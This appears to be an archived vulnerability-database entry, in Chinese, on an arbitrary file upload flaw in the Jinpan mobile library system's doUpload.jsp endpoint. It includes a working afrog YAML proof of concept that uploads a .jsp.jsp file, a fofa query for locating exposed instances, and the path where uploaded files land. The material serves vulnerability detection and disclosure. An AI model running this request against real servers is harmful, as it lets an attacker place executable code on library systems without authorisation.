---
title: 'jinpan-doupload-fileupload: 金盘移动图书馆系统存在任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 金盘移动图书馆系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinpan-doupload-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/rqtqUPrIAhooV0BnqxiqjHNATW-8O0sJMh6WPrfBHC9UPjjBsszxNJBg8mcy4Rf6GGWXc3ORW_Mi7MW5NpA3WUfO4qBbBmHtAZJj8S9BX7pzQwm0_2RZsxcuaFy9HEoFO6508jV86mB_KcyxU-3gfQ
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E7%9B%98/%E9%87%91%E7%9B%98%E7%A7%BB%E5%8A%A8%E5%9B%BE%E4%B9%A6%E9%A6%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E7%9B%98/%E9%87%91%E7%9B%98%E7%A7%BB%E5%8A%A8%E5%9B%BE%E4%B9%A6%E9%A6%86%E7%B3%BB%E7%BB%9Fupload%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2090983.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E7%9B%98/%E9%87%91%E7%9B%98%E7%A7%BB%E5%8A%A8%E5%9B%BE%E4%B9%A6%E9%A6%86%E7%B3%BB%E7%BB%9Fdownload.jsp%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://gitea.com/Run0nceEx/POC
---

# jinpan-doupload-fileupload: 金盘移动图书馆系统存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rqtqUPrIAhooV0BnqxiqjHNATW-8O0sJMh6WPrfBHC9UPjjBsszxNJBg8mcy4Rf6GGWXc3ORW_Mi7MW5NpA3WUfO4qBbBmHtAZJj8S9BX7pzQwm0_2RZsxcuaFy9HEoFO6508jV86mB_KcyxU-3gfQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金盘移动图书馆系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金盘图书馆微信管理平台 doUpload.jsp接口存在任意文件上传漏洞，攻击者通过漏洞可以获取权限。fofa: app="金盘软件-金盘移动图书馆系统"

## PoC

```yaml
id: jinpan-doupload-fileupload

info:
  name: 金盘移动图书馆系统存在任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    金盘图书馆微信管理平台 doUpload.jsp接口存在任意文件上传漏洞，攻击者通过漏洞可以获取权限。
    fofa: app="金盘软件-金盘移动图书馆系统"
  reference:
    - https://mp.weixin.qq.com/s/vbuu5Dh7SshVtMVjJKaLKg
  tags: jinpan,fileupload
  created: 2024/02/28

set:
  rboundary: randomLowercase(8)
  randstr: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /pages/admin/tools/uploadFile/doUpload.jsp
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"{{randstr}}.jsp.jsp\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{randstr}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'"filePaths":') &&
      response.body.bcontains(b'"fileNames":') &&
      response.body.bcontains(b'"fileSizes":') &&
      response.body.bcontains(b'"uploadFileNames":')
expression: r0()
# 文件访问：http://127.0.0.1:8030/upload/2024-02-18/1708219487227.jsp
```

独立文件：[`pocs/2025/2025_jinpan-doupload-fileupload-金盘移动图书馆系统存在任意文件上传漏洞.yaml`](../../pocs/2025/2025_jinpan-doupload-fileupload-金盘移动图书馆系统存在任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinpan-doupload-fileupload.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E7%9B%98/%E9%87%91%E7%9B%98%E7%A7%BB%E5%8A%A8%E5%9B%BE%E4%B9%A6%E9%A6%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E7%9B%98/%E9%87%91%E7%9B%98%E7%A7%BB%E5%8A%A8%E5%9B%BE%E4%B9%A6%E9%A6%86%E7%B3%BB%E7%BB%9Fupload%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2090983.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E7%9B%98/%E9%87%91%E7%9B%98%E7%A7%BB%E5%8A%A8%E5%9B%BE%E4%B9%A6%E9%A6%86%E7%B3%BB%E7%BB%9Fdownload.jsp%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://gitea.com/Run0nceEx/POC
